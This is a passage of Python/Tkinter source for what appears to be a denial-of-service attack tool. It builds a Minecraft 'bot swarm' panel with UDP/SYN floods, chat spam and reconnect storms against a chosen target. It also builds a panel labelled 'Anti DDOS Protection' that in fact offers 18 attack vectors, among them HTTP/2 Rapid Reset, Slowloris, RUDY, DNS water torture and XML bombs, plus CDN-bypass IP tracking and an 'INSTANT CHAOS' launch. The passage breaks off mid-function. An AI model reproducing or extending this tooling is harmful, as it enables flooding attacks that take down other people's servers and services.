    def _ll(self,msg,tag="c"):
        M={WHITE:"w",GREEN:"g",GREEN_BRIGHT:"g2",RED:"r",RED_BRIGHT:"r2",
           ORANGE:"o",ORANGE_HI:"o2",CYAN:"c",GREY_HI:"gr",YELLOW:"y",PURPLE:"p",
           MC_GREEN:"mc",BLUE:"b",NUKE_COL:"nk",BENCH_COL:"fb",TLS_COL:"tl",
           DNS_COL:"dn",SLOW_COL:"sl",ICMP_COL:"ic",ULTRA_COL:"um",ULTRAPLUS_COL:"up",
           MODE_COL:"md",AMBER:"am",PINK:"pk",GOLD:"gd",PROXY_ON:"px",PROXY_LIVE:"pxl",
           PROXY_DEAD:"pxd",PROXY_TEST:"pxt"}
        t=M.get(tag,tag) if isinstance(tag,str) else "c"
        self.log.config(state="normal"); self.log.insert("end",msg+"\n",t)
        self.log.see("end"); self.log.config(state="disabled")

    def _poll(self):
        M={WHITE:"w",GREEN:"g",GREEN_BRIGHT:"g2",RED:"r",RED_BRIGHT:"r2",
           ORANGE:"o",ORANGE_HI:"o2",CYAN:"c",GREY_HI:"gr",YELLOW:"y",PURPLE:"p",
           MC_GREEN:"mc",BLUE:"b",NUKE_COL:"nk",BENCH_COL:"fb",TLS_COL:"tl",
           DNS_COL:"dn",SLOW_COL:"sl",ICMP_COL:"ic",ULTRA_COL:"um",ULTRAPLUS_COL:"up",
           MODE_COL:"md",AMBER:"am",PINK:"pk",GOLD:"gd",PROXY_ON:"px",PROXY_LIVE:"pxl",
           PROXY_DEAD:"pxd",PROXY_TEST:"pxt"}
        try:
            while True:
                msg,col=_log_queue.get_nowait(); self._ll(msg,M.get(col,"c"))
        except queue.Empty: pass
        self.root.after(50,self._poll)

    def _sys_poll(self):
        b=_bots()
        self._bots_bar.config(text=f"BOTS/PROCS: {b}")
        try: self._else_bots_lbl.config(text=f"PROCS: {b}")
        except: pass
        self.root.after(1000,self._sys_poll)


    # ── MC BOT TAB  v14 ───────────────────────────────────────────────────────
    def _build_mc_tab(self):
        p = self.tab_mc

        # ── header ────────────────────────────────────────────────────────────
        hdr = tk.Frame(p, bg=BG2, pady=10, padx=18); hdr.pack(fill="x")
        tk.Label(hdr, text="⛏  MC BOT SWARM  v14", bg=BG2, fg=MC_GREEN,
                 font=self.fs2).pack(side="left")
        tk.Label(hdr,
                 text="  —  wave bursts · bots/sec · chat spam · skin waste · "
                      "version cycle · reconnect storm · unlimited bots",
                 bg=BG2, fg=GREY_HI, font=self.fl).pack(side="left")
        tk.Frame(p, bg=BORDER, height=1).pack(fill="x")

        # ── row 1: target + core params ───────────────────────────────────────
        cfg = tk.Frame(p, bg=BG3, pady=8, padx=18); cfg.pack(fill="x")

        def cf(parent, lbl, var, w=10):
            f = tk.Frame(parent, bg=BG3); f.pack(side="left", padx=6)
            tk.Label(f, text=lbl, bg=BG3, fg=GREY_HI, font=self.fl).pack(anchor="w")
            tk.Entry(f, textvariable=var, bg=BG4, fg=WHITE,
                     insertbackground=WHITE, relief="flat", bd=0,
                     font=self.fm2, width=w).pack(ipady=4)

        self.vmc_host  = tk.StringVar(value="")
        self.vmc_port  = tk.StringVar(value="25565")
        self.vmc_bots  = tk.StringVar(value="500")
        self.vmc_hold  = tk.StringVar(value="2000")
        self.vmc_udp   = tk.StringVar(value="8")
        self.vmc_syn   = tk.StringVar(value="4")

        cf(cfg, "TARGET IP / DOMAIN", self.vmc_host, 22)
        cf(cfg, "PORT",               self.vmc_port,  6)
        cf(cfg, "BOT COUNT\n(unlimited)", self.vmc_bots, 8)
        cf(cfg, "HOLD ms",            self.vmc_hold,  7)
        cf(cfg, "UDP THREADS",        self.vmc_udp,   5)
        cf(cfg, "SYN THREADS\n(root)", self.vmc_syn,  5)

        tk.Frame(p, bg=BORDER, height=1).pack(fill="x")

        # ── row 2: wave config + name pool ────────────────────────────────────
        wf = tk.Frame(p, bg=BG3, pady=6, padx=18); wf.pack(fill="x")
        tk.Label(wf, text="WAVE ENGINE:", bg=BG3, fg=ORANGE,
                 font=self.ftag).pack(side="left", padx=(0,10))

        self.vmc_wave_size = tk.StringVar(value="0")
        self.vmc_wave_int  = tk.StringVar(value="0")
        cf(wf, "WAVE SIZE\n(0=flat burst)", self.vmc_wave_size, 8)
        cf(wf, "WAVE INTERVAL ms\n(0=instant)", self.vmc_wave_int, 8)

        tk.Frame(wf, bg=BG3, width=24).pack(side="left")
        self._mc_name_pool_var  = tk.StringVar(value="no pool loaded")
        self._mc_name_pool_data: list = []
        tk.Label(wf, text="NAME POOL:", bg=BG3, fg=GREY_HI,
                 font=self.fl).pack(side="left", padx=(8,2))
        tk.Label(wf, textvariable=self._mc_name_pool_var,
                 bg=BG3, fg=CYAN, font=self.fl, width=16).pack(side="left")
        tk.Button(wf, text="📂 LOAD TXT", bg=BG4, fg=CYAN, relief="flat", bd=0,
                  font=self.fl, padx=6, pady=2, cursor="hand2",
                  command=self._mc_load_name_pool).pack(side="left", padx=4)
        tk.Button(wf, text="✖ CLR", bg=BG4, fg=GREY_HI, relief="flat", bd=0,
                  font=self.fl, padx=6, pady=2, cursor="hand2",
                  command=self._mc_clear_name_pool).pack(side="left")

        # v15: unlimited name mode toggle
        tk.Frame(wf, bg=BG3, width=18).pack(side="left")
        self._mc_unlimited_var = tk.BooleanVar(value=False)
        def _toggle_unlim():
            global _MC_UNLIMITED
            _MC_UNLIMITED = self._mc_unlimited_var.get()
            self._mc_unlim_lbl.config(
                text="∞ UNLIMITED" if _MC_UNLIMITED else "400 base+nums",
                fg=ACID_GREEN if _MC_UNLIMITED else GREY_HI)
        tk.Checkbutton(wf, text="∞ UNLIMITED NAMES",
                       variable=self._mc_unlimited_var,
                       bg=BG3, fg=ACID_GREEN, selectcolor=BG4,
                       activebackground=BG3, activeforeground=ACID_GREEN,
                       font=self.fl, command=_toggle_unlim).pack(side="left", padx=(0,4))
        self._mc_unlim_lbl = tk.Label(wf, text="400 base+nums",
                                      bg=BG3, fg=GREY_HI, font=self.fl)
        self._mc_unlim_lbl.pack(side="left")

        tk.Frame(p, bg=BORDER, height=1).pack(fill="x")

        # ── row 3: mode flags + layer 3 ──────────────────────────────────────
        mf = tk.Frame(p, bg=BG2, pady=6, padx=18); mf.pack(fill="x")
        tk.Label(mf, text="L3:", bg=BG2, fg=GREY_HI,
                 font=self.ftag).pack(side="left", padx=(0,6))
        self.vmc_proto = tk.StringVar(value="both")
        for txt, val, col in [("UDP","udp",BLUE),
                               ("SYN","syn",RED_BRIGHT),
                               ("UDP+SYN","both",ORANGE),
                               ("Bots only","none",GREY_HI)]:
            tk.Radiobutton(mf, text=txt, variable=self.vmc_proto, value=val,
                           bg=BG2, fg=col, selectcolor=BG3,
                           activebackground=BG2, activeforeground=col,
                           font=self.fm, cursor="hand2").pack(side="left", padx=5)

        tk.Frame(mf, bg=BG2, width=16).pack(side="left")
        tk.Label(mf, text="BOT FLAGS:", bg=BG2, fg=GREY_HI,
                 font=self.ftag).pack(side="left", padx=(0,4))

        self.vmc_chat_spam  = tk.BooleanVar(value=False)
        self.vmc_skin_waste = tk.BooleanVar(value=False)
        self.vmc_ver_cycle  = tk.BooleanVar(value=False)
        self.vmc_storm      = tk.BooleanVar(value=False)

        for txt, var, col in [
            ("💬 CHAT SPAM",  self.vmc_chat_spam,  YELLOW),
            ("🎨 SKIN WASTE", self.vmc_skin_waste, PURPLE),
            ("🔄 VER CYCLE",  self.vmc_ver_cycle,  CYAN),
            ("⚡ STORM",      self.vmc_storm,      ORANGE),
        ]:
            tk.Checkbutton(mf, text=txt, variable=var, bg=BG2, fg=col,
                           selectcolor=BG3, activebackground=BG2,
                           activeforeground=col, font=self.fm,
                           cursor="hand2").pack(side="left", padx=5)

        tk.Frame(p, bg=BORDER, height=1).pack(fill="x")

        # ── chat text ─────────────────────────────────────────────────────────
        ctf = tk.Frame(p, bg=BG3, pady=4, padx=18); ctf.pack(fill="x")
        tk.Label(ctf, text="CHAT TEXT (blank=random):", bg=BG3, fg=GREY_HI,
                 font=self.fl).pack(side="left", padx=(0,6))
        self.vmc_chat_text = tk.StringVar(value="")
        tk.Entry(ctf, textvariable=self.vmc_chat_text, bg=BG4, fg=YELLOW,
                 insertbackground=WHITE, relief="flat", bd=0,
                 font=self.fm2, width=50).pack(side="left", ipady=3)

        tk.Frame(p, bg=BORDER, height=1).pack(fill="x")

        # ── BOTS/SEC mega display + stat bar + sparkline ──────────────────────
        bps_row = tk.Frame(p, bg=BG, pady=4, padx=18); bps_row.pack(fill="x")

        bps_f = tk.Frame(bps_row, bg=BG); bps_f.pack(side="left", padx=(0,16))
        tk.Label(bps_f, text="Bot P/S", bg=BG, fg=GREY_HI, font=self.fsc).pack()
        self._mc_bps_lbl = tk.Label(
            bps_f, text="0", bg=BG, fg=GREEN_ACID,
            font=tkfont.Font(family="Consolas", size=34, weight="bold"),
            width=7, anchor="center")
        self._mc_bps_lbl.pack()

        sb = tk.Frame(bps_row, bg=BG4, pady=4, padx=8); sb.pack(side="left", fill="y")

        def _stat(lbl, col, w=8):
            f = tk.Frame(sb, bg=BG4); f.pack(side="left", padx=8)
            tk.Label(f, text=lbl, bg=BG4, fg=GREY_HI, font=self.fsc).pack()
            v = tk.Label(f, text="0", bg=BG4, fg=col,
                         font=tkfont.Font(family="Consolas", size=15, weight="bold"),
                         width=w, anchor="center")
            v.pack(); return v

        self._mc_active_lbl = _stat("ACTIVE",    MC_GREEN,    7)
        self._mc_joins_lbl  = _stat("JOINS",     CYAN,        9)
        self._mc_kicks_lbl  = _stat("DISC",      RED_BRIGHT,  7)
        self._mc_fails_lbl  = _stat("FAILS",     RED_DIM,     7)
        self._mc_chat_lbl   = _stat("CHAT",      YELLOW,      8)
        self._mc_udp_lbl    = _stat("UDP",        BLUE,        10)
        self._mc_syn_lbl    = _stat("SYN",        RED,         10)

        # sparkline
        spark_f = tk.Frame(bps_row, bg=BG, padx=10); spark_f.pack(side="left", fill="both", expand=True)
        tk.Label(spark_f, text="JOINS/SEC — last 30s", bg=BG, fg=GREY_HI, font=self.fsc).pack(anchor="w")
        self._mc_spark = tk.Canvas(spark_f, bg=BG2, bd=0, highlightthickness=0, height=60)
        self._mc_spark.pack(fill="both", expand=True)
        self._mc_spark_data: list = [0] * 30

        tk.Frame(p, bg=BORDER, height=1).pack(fill="x")

        # ── activity log ──────────────────────────────────────────────────────
        bc = tk.Frame(p, bg=BG, pady=3, padx=18); bc.pack(fill="x")
        tk.Label(bc, text="BOT ACTIVITY LOG", bg=BG, fg=GREY_HI,
                 font=self.fsc).pack(side="left")
        tk.Button(bc, text="CLR", bg=BG3, fg=GREY_HI, relief="flat", bd=0,
                  font=self.fl, padx=6, pady=1,
                  command=self._mc_clr_log).pack(side="right")

        lf2 = tk.Frame(p, bg=BG); lf2.pack(fill="both", expand=True)
        self._mc_log = tk.Text(
            lf2, bg=BG, fg=MC_GREEN,
            font=self.fm, insertbackground=WHITE,
            selectbackground=BORDER, relief="flat",
            bd=0, padx=14, pady=6, state="disabled",
            wrap="none", height=10)
        mcsb = tk.Scrollbar(lf2, command=self._mc_log.yview,
                            bg=BG2, troughcolor=BG, activebackground=BORDER)
        self._mc_log.configure(yscrollcommand=mcsb.set)
        mcsb.pack(side="right", fill="y")
        self._mc_log.pack(side="left", fill="both", expand=True)
        for tag, col in [("g", MC_GREEN), ("r", RED), ("c", CYAN),
                         ("o", ORANGE), ("gr", GREY_HI), ("w", WHITE),
                         ("y", YELLOW), ("pk", PINK)]:
            self._mc_log.tag_configure(tag, foreground=col)

        # ── launch / stop ─────────────────────────────────────────────────────
        bf = tk.Frame(p, bg=BG, pady=8, padx=18); bf.pack(fill="x")
        self._mc_launch_btn = tk.Button(
            bf, text="⛏  LAUNCH SWARM",
            bg=MC_GREEN, fg=BG,
            font=tkfont.Font(family="Consolas", size=12, weight="bold"),
            relief="flat", bd=0, padx=20, pady=10, cursor="hand2",
            activebackground=GREEN_BRIGHT, activeforeground=BG,
            command=self._launch_mc_swarm)
        self._mc_launch_btn.pack(side="left", padx=(0, 8))

        self._mc_stop_btn = tk.Button(
            bf, text="■  STOP",
            bg="#3a1500", fg="#888",
            font=self.fb, relief="flat", bd=0,
            padx=14, pady=10, cursor="hand2",
            activebackground=RED, activeforeground=WHITE,
            state="disabled", command=self._stop_mc_swarm)
        self._mc_stop_btn.pack(side="left", padx=(0, 16))

        self._mc_status_lbl = tk.Label(
            bf, text="IDLE — configure above and launch",
            bg=BG, fg=GREY_HI, font=self.ft2)
        self._mc_status_lbl.pack(side="left")

        self._mc_wave_lbl = tk.Label(bf, text="", bg=BG, fg=ORANGE, font=self.fm2)
        self._mc_wave_lbl.pack(side="right", padx=10)

        self._mc_poll()

    def _mc_ll(self, msg, tag="g"):
        try:
            self._mc_log.config(state="normal")
            self._mc_log.insert("end", msg + "\n", tag)
            self._mc_log.see("end")
            self._mc_log.config(state="disabled")
        except Exception: pass

    def _mc_clr_log(self):
        try:
            self._mc_log.config(state="normal")
            self._mc_log.delete("1.0", "end")
            self._mc_log.config(state="disabled")
        except Exception: pass

    def _mc_load_name_pool(self):
        path = filedialog.askopenfilename(
            title="Load name pool (one name per line)",
            filetypes=[("Text files","*.txt"),("All files","*.*")])
        if not path: return
        try:
            with open(path, "r", errors="ignore") as f:
                names = [ln.strip() for ln in f if ln.strip()]
            self._mc_name_pool_data = names
            self._mc_name_pool_var.set(f"{len(names)} names")
            self._mc_ll(f"[MC] name pool loaded: {len(names)} names from {os.path.basename(path)}", "c")
        except Exception as e:
            self._mc_ll(f"[MC] pool load error: {e}", "r")

    def _mc_clear_name_pool(self):
        self._mc_name_pool_data = []
        self._mc_name_pool_var.set("no pool loaded")
        self._mc_ll("[MC] name pool cleared — using autogen", "gr")

    def _mc_draw_sparkline(self, bps: int):
        """Update the 30-sample sparkline canvas."""
        self._mc_spark_data.append(bps)
        if len(self._mc_spark_data) > 30:
            self._mc_spark_data = self._mc_spark_data[-30:]
        try:
            c = self._mc_spark
            c.delete("all")
            w = c.winfo_width() or 300
            h = c.winfo_height() or 60
            if not any(self._mc_spark_data): return
            mx = max(self._mc_spark_data) or 1
            n  = len(self._mc_spark_data)
            bw = w / n
            for i, v in enumerate(self._mc_spark_data):
                bar_h = int((v / mx) * (h - 4))
                x0 = int(i * bw) + 1
                x1 = int((i + 1) * bw) - 1
                y0 = h - bar_h
                y1 = h
                # color ramps green → acid green by height
                intensity = v / mx
                r = int(0x00 + 0x39 * intensity)
                g = int(0xae + (0xff - 0xae) * intensity)
                b = int(0x60 + 0x14 * intensity)
                col = f"#{r:02x}{g:02x}{b:02x}"
                c.create_rectangle(x0, y0, x1, y1, fill=col, outline="")
        except Exception: pass

    def _mc_poll(self):
        try:
            conn, joins, kicks, udp, syn, fails, chat = MC_SWARM.snapshot()
            bps = MC_SWARM.bots_per_sec()

            # update stat labels
            self._mc_active_lbl.config(text=f"{conn:,}")
            self._mc_joins_lbl.config(text=f"{joins:,}")
            self._mc_kicks_lbl.config(text=f"{kicks:,}")
            self._mc_fails_lbl.config(text=f"{fails:,}")
            self._mc_chat_lbl.config(text=f"{chat:,}")
            self._mc_udp_lbl.config(text=f"{udp:,}")
            self._mc_syn_lbl.config(text=f"{syn:,}")

            # bots/sec mega display — pulse color at high rates
            bps_col = GREEN_ACID if bps > 0 else GREY_HI
            if bps > 500:   bps_col = ORANGE
            if bps > 2000:  bps_col = NUKE_COL
            self._mc_bps_lbl.config(text=f"{bps:,}", fg=bps_col)

            # sparkline
            self._mc_draw_sparkline(bps)

            # status bar
            if conn > 0:
                self._mc_status_lbl.config(
                    text=f"▶  {conn:,} active | {joins:,} joins | "
                         f"{kicks:,} disc | {fails:,} fail | {bps:,}/s",
                    fg=MC_GREEN)
            elif joins > 0:
                self._mc_status_lbl.config(
                    text=f"reconnecting… {joins:,} joined | {kicks:,} disc | {fails:,} fail",
                    fg=YELLOW)
        except Exception: pass
        self.root.after(500, self._mc_poll)

    def _launch_mc_swarm(self):
        host = self.vmc_host.get().strip()
        if not host:
            self._mc_ll("[!] no target", "r"); return
        try:
            port          = int(self.vmc_port.get())
            n_bots        = max(1, int(self.vmc_bots.get()))   # no cap
            hold_ms       = max(0, int(self.vmc_hold.get()))
            proto         = self.vmc_proto.get()
            udp_thr       = int(self.vmc_udp.get()) if proto in ("udp","both") else 0
            syn_thr       = int(self.vmc_syn.get()) if proto in ("syn","both") else 0
            wave_size     = max(0, int(self.vmc_wave_size.get()))
            wave_int_ms   = max(0, int(self.vmc_wave_int.get()))
            chat_spam     = self.vmc_chat_spam.get()
            chat_text     = self.vmc_chat_text.get().strip()
            skin_waste    = self.vmc_skin_waste.get()
            ver_cycle     = self.vmc_ver_cycle.get()
            storm_mode    = self.vmc_storm.get()
            name_pool     = list(self._mc_name_pool_data) if self._mc_name_pool_data else []
        except Exception as e:
            self._mc_ll(f"[!] config error: {e}", "r"); return

        self._mc_launch_btn.config(state="disabled")
        self._mc_stop_btn.config(state="normal", bg=RED, fg=WHITE)
        self._mc_status_lbl.config(text="LAUNCHING...", fg=ORANGE)
        self._mc_wave_lbl.config(text="")

        _TAG = {MC_GREEN:"g", GREEN_ACID:"g", GREEN_BRIGHT:"g",
                RED:"r", RED_BRIGHT:"r",
                CYAN:"c", PROXY_ON:"c", BLUE:"c",
                ORANGE:"o", AMBER:"o",
                GREY_HI:"gr", WHITE:"w",
                YELLOW:"y", PINK:"pk"}

        def _log(msg, col):
            tag = _TAG.get(col, "g")
            self.root.after(0, lambda m=msg, t=tag: self._mc_ll(m, t))

        threading.Thread(
            target=MC_SWARM.start,
            args=(host, port, n_bots, hold_ms, udp_thr, syn_thr),
            kwargs=dict(
                wave_size=wave_size,
                wave_interval_ms=wave_int_ms,
                chat_spam=chat_spam,
                chat_text=chat_text,
                skin_waste=skin_waste,
                ver_cycle=ver_cycle,
                storm_mode=storm_mode,
                name_pool=name_pool,
                log_cb=_log,
            ),
            daemon=True).start()

        flags = []
        if chat_spam:  flags.append("CHAT")
        if skin_waste: flags.append("SKIN")
        if ver_cycle:  flags.append("VER-CYCLE")
        if storm_mode: flags.append("STORM")
        self._mc_ll(
            f"[MC] ⛏ {n_bots:,} bots → {host}:{port} | "
            f"wave={wave_size or 'flat'} wint={wave_int_ms}ms | "
            f"hold={hold_ms}ms | {' '.join(flags) or 'standard'}", "c")
        self._mc_ll(
            f"[MC] UDP={udp_thr} SYN={syn_thr} | "
            f"pool={len(name_pool)} | {len(_MC_PROTOS)} proto variants", "gr")

    def _stop_mc_swarm(self):
        MC_SWARM.stop()
        self._mc_launch_btn.config(state="normal")
        self._mc_stop_btn.config(state="disabled", bg="#3a1500", fg="#888")
        self._mc_status_lbl.config(text="STOPPED", fg=YELLOW)
        self._mc_wave_lbl.config(text="")
        self._mc_ll("[MC] swarm stopped", "o")


# ══════════════════════════════════════════════════════════════════════════════
#  ENTRY POINT
# ══════════════════════════════════════════════════════════════════════════════
    # ══════════════════════════════════════════════════════════════════════════
    #  ANTI DDOS PROTECTION TAB  (v12 new)
    # ══════════════════════════════════════════════════════════════════════════

    def _build_anti_bypass_tab(self):
        p=self.tab_bypass
        # header
        hdr=tk.Frame(p,bg=BG2,pady=10,padx=18); hdr.pack(fill="x")
        tk.Label(hdr,text="🛡 Anti DDOS Protection  —  World-Class Stress Tester",bg=BG2,fg=PINK,
                 font=tkfont.Font(family="Consolas",size=14,weight="bold")).pack(side="left")
        tk.Label(hdr,text="  18 vectors  |  live IP tracking  |  adaptive ramp  |  target profiler",
                 bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")

        # target + profiler row
        tr=tk.Frame(p,bg=BG3,pady=10,padx=18); tr.pack(fill="x")
        def _lbl(pr,txt): tk.Label(pr,text=txt,bg=BG3,fg=GREY_HI,font=self.fl).pack(side="left")
        def _ent(pr,var,w):
            tk.Entry(pr,textvariable=var,bg=BG4,fg=WHITE,insertbackground=WHITE,
                     relief="flat",bd=0,font=self.fm2,width=w).pack(side="left",padx=(4,12),ipady=4)
        self._bypass_domain_var=tk.StringVar(value="")
        self._bypass_port_var=tk.StringVar(value="443")
        self._bypass_thr_var=tk.StringVar(value=str(max(4,(os.cpu_count() or 4)*2)))
        self._bypass_int_var=tk.StringVar(value="5")
        self._bypass_ramp_var=tk.BooleanVar(value=False)

        _lbl(tr,"DOMAIN")
        tk.Entry(tr,textvariable=self._bypass_domain_var,bg=BG4,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=28).pack(side="left",padx=(4,12),ipady=4)
        _lbl(tr,"PORT");        _ent(tr,self._bypass_port_var,6)
        _lbl(tr,"THREADS/VEC"); _ent(tr,self._bypass_thr_var,5)
        _lbl(tr,"RESOLVE s");   _ent(tr,self._bypass_int_var,4)

        tk.Checkbutton(tr,text=" RAMP MODE",variable=self._bypass_ramp_var,
                       bg=BG3,fg=YELLOW,selectcolor=BG4,activebackground=BG3,
                       activeforeground=WHITE,font=self.fl,cursor="hand2").pack(side="left",padx=6)

        self._bypass_profile_btn=tk.Button(tr,text="🔍 PROFILE TARGET",bg=BG4,fg=CYAN,
                                           relief="flat",bd=0,font=self.fl,padx=8,pady=3,cursor="hand2",
                                           command=self._run_target_profiler)
        self._bypass_profile_btn.pack(side="left",padx=(8,0))

        tk.Frame(p,bg=BORDER_HI,height=1).pack(fill="x")

        # profiler results panel
        self._profiler_frame=tk.Frame(p,bg=BG3,pady=6,padx=18)
        self._profiler_frame.pack(fill="x")
        self._profiler_lbl=tk.Label(self._profiler_frame,text="[PROFILER] idle — click 🔍 to scan target before attacking",
                                     bg=BG3,fg=GREY_HI,font=self.fm,justify="left",anchor="w")
        self._profiler_lbl.pack(fill="x")
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")

        # vector grid — 18 vectors in 3 columns
        vc_hdr=tk.Frame(p,bg=BG,pady=5,padx=18); vc_hdr.pack(fill="x")
        tk.Label(vc_hdr,text="ATTACK VECTORS  —  18 total  |  CHAOS = all  |  per-vector kill switches",
                 bg=BG,fg=ORANGE,font=self.ftag).pack(side="left")
        vc_row=tk.Frame(p,bg=BG,padx=18,pady=2); vc_row.pack(fill="x")

        _VEC_INFO=[
            # (key, label, color)
            ("http_flood",       "HTTP/1.1 Cache-Bust Flood",          CYAN),
            ("tls_flood",        "HTTPS TLS Handshake Flood",          BLUE),
            ("h2_rapid_reset",   "HTTP/2 Rapid Reset CVE-44487",       PURPLE),
            ("tls_reneg",        "TLS Renegotiation Exhaust",          PINK),
            ("http_pipeline",    "HTTP Pipeline 256-req Burst",        YELLOW),
            ("slowloris",        "Slowloris (real domain Host)",       ORANGE),
            ("rudy",             "RUDY Slow-POST body drip",           AMBER),
            ("quic_flood",       "QUIC UDP/443 Initial Flood",         GREEN_BRIGHT),
            ("dns_water_torture","DNS Water Torture (NX flood)",       CYAN),
            ("graphql_bomb",     "GraphQL Complexity Bomb",            PURPLE),
            ("websocket_hold",   "WebSocket Hold + Ping Storm",        BLUE),
            ("http_range_flood", "HTTP Range Seek Flood",              YELLOW),
            ("multipart_slow",   "Slow Multipart 100MB Upload",        ORANGE),
            ("xml_bomb",         "XML Billion-Laughs Bomb",            PINK),
            ("auth_flood",       "Auth Endpoint Flood (login/oauth)",  RED_BRIGHT),
            ("session_exhaust",  "Session Table Exhaustion",           AMBER),
            ("cache_poison",     "Cache Poison + Edge Overflow",       NUKE_COL),
            ("h2_continuation",  "HTTP/2 CONTINUATION Flood CVE-27316",PURPLE),
        ]

        self._bypass_vec_vars={}
        self._bypass_vec_btns={}
        for i,(key,label,col) in enumerate(_VEC_INFO):
            v=tk.BooleanVar(value=True); self._bypass_vec_vars[key]=v
            cb=tk.Checkbutton(vc_row,text=f" {label}",variable=v,bg=BG4,fg=col,
                              selectcolor=BG3,activebackground=BG4,activeforeground=WHITE,
                              font=self.fl,relief="flat",bd=0,padx=6,pady=3,cursor="hand2",
                              highlightthickness=1,highlightcolor=col,highlightbackground=BORDER)
            cb.grid(row=i//3,column=i%3,padx=3,pady=1,sticky="w")
            self._bypass_vec_btns[key]=(cb,col)

        # quick-select row
        sel_row=tk.Frame(p,bg=BG,padx=18,pady=4); sel_row.pack(fill="x")
        bkw=dict(relief="flat",bd=0,font=self.fl,padx=8,pady=3,cursor="hand2")
        tk.Button(sel_row,text="✅ ALL",bg=BG3,fg=GREEN_BRIGHT,
                  command=lambda:[v.set(True) for v in self._bypass_vec_vars.values()],**bkw).pack(side="left",padx=(0,3))
        tk.Button(sel_row,text="⬛ NONE",bg=BG3,fg=GREY_HI,
                  command=lambda:[v.set(False) for v in self._bypass_vec_vars.values()],**bkw).pack(side="left",padx=(0,3))
        tk.Button(sel_row,text="☠ CHAOS ALL 18",bg=NUKE_COL,fg=WHITE,
                  font=self.fb,padx=14,pady=3,cursor="hand2",relief="flat",bd=0,
                  command=lambda:[v.set(True) for v in self._bypass_vec_vars.values()]).pack(side="left",padx=(0,8))
        tk.Button(sel_row,text="🌐 HTTP",bg=BG3,fg=CYAN,
                  command=lambda:[self._bypass_vec_vars[k].set(k in("http_flood","http_pipeline","slowloris","rudy","http_range_flood","auth_flood","session_exhaust","cache_poison")) for k in self._bypass_vec_vars],**bkw).pack(side="left",padx=(0,3))
        tk.Button(sel_row,text="🔒 TLS",bg=BG3,fg=BLUE,
                  command=lambda:[self._bypass_vec_vars[k].set(k in("tls_flood","h2_rapid_reset","tls_reneg","h2_continuation")) for k in self._bypass_vec_vars],**bkw).pack(side="left",padx=(0,3))
        tk.Button(sel_row,text="🐢 SLOW",bg=BG3,fg=AMBER,
                  command=lambda:[self._bypass_vec_vars[k].set(k in("slowloris","rudy","multipart_slow","websocket_hold")) for k in self._bypass_vec_vars],**bkw).pack(side="left",padx=(0,3))
        tk.Button(sel_row,text="💣 BOMBS",bg=BG3,fg=PINK,
                  command=lambda:[self._bypass_vec_vars[k].set(k in("graphql_bomb","xml_bomb","dns_water_torture","cache_poison")) for k in self._bypass_vec_vars],**bkw).pack(side="left",padx=(0,3))
        tk.Button(sel_row,text="⚡ L7 CRUSH",bg=BG3,fg=PURPLE,
                  command=lambda:[self._bypass_vec_vars[k].set(k in("h2_rapid_reset","http_pipeline","slowloris","rudy","tls_reneg","h2_continuation","session_exhaust","auth_flood")) for k in self._bypass_vec_vars],**bkw).pack(side="left")

        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")

        # live stats bar
        sb2=tk.Frame(p,bg=BG4,pady=7,padx=18); sb2.pack(fill="x")
        def _st(lbl,col,w=10):
            f=tk.Frame(sb2,bg=BG4); f.pack(side="left",padx=10)
            tk.Label(f,text=lbl,bg=BG4,fg=GREY_HI,font=self.fsc).pack()
            v=tk.Label(f,text="—",bg=BG4,fg=col,
                       font=tkfont.Font(family="Consolas",size=15,weight="bold"),
                       width=w,anchor="center")
            v.pack(); return v

        self._byp_elapsed_lbl =_st("ELAPSED",WHITE,8)
        self._byp_threads_lbl =_st("THREADS",CYAN,8)
        self._byp_vectors_lbl =_st("VECTORS",ORANGE,6)
        self._byp_pkts_lbl    =_st("PKTS SENT",GREEN_BRIGHT,12)
        self._byp_drop_lbl    =_st("DROPS",RED_BRIGHT,8)
        self._byp_domain_lbl  =_st("DOMAIN",PINK,24)
        self._byp_ips_lbl     =_st("LIVE IPs",CYAN,28)
        self._byp_health_lbl  =_st("SERVER",YELLOW,10)

        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")

        # status + health ping
        status_row=tk.Frame(p,bg=BG,padx=18,pady=4); status_row.pack(fill="x")
        self._bypass_status_lbl=tk.Label(status_row,text="IDLE — profile target first, then select vectors and fire",
                                          bg=BG,fg=GREY_HI,font=self.ft2)
        self._bypass_status_lbl.pack(side="left")
        self._health_ping_lbl=tk.Label(status_row,text="",bg=BG,fg=GREY_HI,font=self.fl)
        self._health_ping_lbl.pack(side="right")

        # launch/stop row
        bf=tk.Frame(p,bg=BG,pady=10,padx=18); bf.pack(fill="x")
        self._bypass_launch_btn=tk.Button(
            bf,text="🛡  LAUNCH BYPASS FLOOD",bg=PINK,fg=BG,
            font=tkfont.Font(family="Consolas",size=13,weight="bold"),
            relief="flat",bd=0,padx=24,pady=12,cursor="hand2",
            activebackground=RED_BRIGHT,activeforeground=WHITE,
            command=self._launch_bypass_domain)
        self._bypass_launch_btn.pack(side="left",padx=(0,10))

        self._bypass_stop_btn=tk.Button(
            bf,text="■  STOP",bg="#3a1500",fg="#888",font=self.fb,
            relief="flat",bd=0,padx=16,pady=12,cursor="hand2",
            activebackground=RED,activeforeground=WHITE,state="disabled",
            command=self._stop_bypass)
        self._bypass_stop_btn.pack(side="left",padx=(0,10))

        self._bypass_chaos_btn=tk.Button(
            bf,text="☠  INSTANT CHAOS",bg=NUKE_COL,fg=WHITE,
            font=tkfont.Font(family="Consolas",size=11,weight="bold"),
            relief="flat",bd=0,padx=18,pady=12,cursor="hand2",
            activebackground=RED_BRIGHT,activeforeground=WHITE,
            command=self._launch_chaos_instant)
        self._bypass_chaos_btn.pack(side="left")

        self._bypass_running=False; self._bypass_stop_ev=threading.Event()
        self._bypass_tracker=None; self._bypass_sent_ref=[0]

        # health monitor loop
        self._health_check_active=False
        tk.Label(p,text="⚠  domain-aware | follows CDN IP rotation | real SNI | cache-busting | 18 vectors | ramp mode auto-escalates pressure",
                 bg=BG,fg=GREY_HI,font=self.fsc,pady=3).pack(fill="x",padx=18)

    def _run_target_profiler(self):
        domain=self._bypass_domain_var.get().strip()
        if not domain: self._ll("[PROFILER] enter domain first","r2"); return
        try: port=int(self._bypass_port_var.get())
        except: port=80
        self._profiler_lbl.config(text=f"[PROFILER] scanning {domain}:{port} ...",fg=YELLOW)
        self._bypass_profile_btn.config(state="disabled")
        def _run():
            try:
